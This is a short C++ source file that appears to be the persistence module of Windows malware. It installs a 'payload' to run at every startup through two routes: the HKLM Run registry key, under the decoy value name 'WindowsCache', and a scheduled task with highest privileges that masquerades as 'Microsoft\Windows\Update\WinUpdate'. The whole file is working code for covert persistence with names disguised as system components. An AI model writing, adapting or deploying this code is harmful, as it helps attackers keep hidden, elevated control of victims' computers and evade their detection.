#include "persistence.h"
#include <windows.h>
#include <string>

bool SetRegistryPersistence(const std::wstring& payloadPath) {
    HKEY hKey;
    LONG result = RegOpenKeyExW(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
        0, KEY_SET_VALUE, &hKey);
    if (result == ERROR_SUCCESS) {
        result = RegSetValueExW(hKey, L"WindowsCache", 0, REG_SZ,
            (const BYTE*)payloadPath.c_str(),
            (DWORD)((payloadPath.size() + 1) * sizeof(wchar_t)));
        RegCloseKey(hKey);
        return result == ERROR_SUCCESS;
    }
    return false;
}

bool SetTaskSchedulerPersistence(const std::wstring& payloadPath) {
    std::wstring cmd = L"schtasks /create /tn \"Microsoft\\Windows\\Update\\WinUpdate\" /tr \"" +
                       payloadPath + L"\" /sc onlogon /rl highest /f";
    return _wsystem(cmd.c_str()) == 0;
}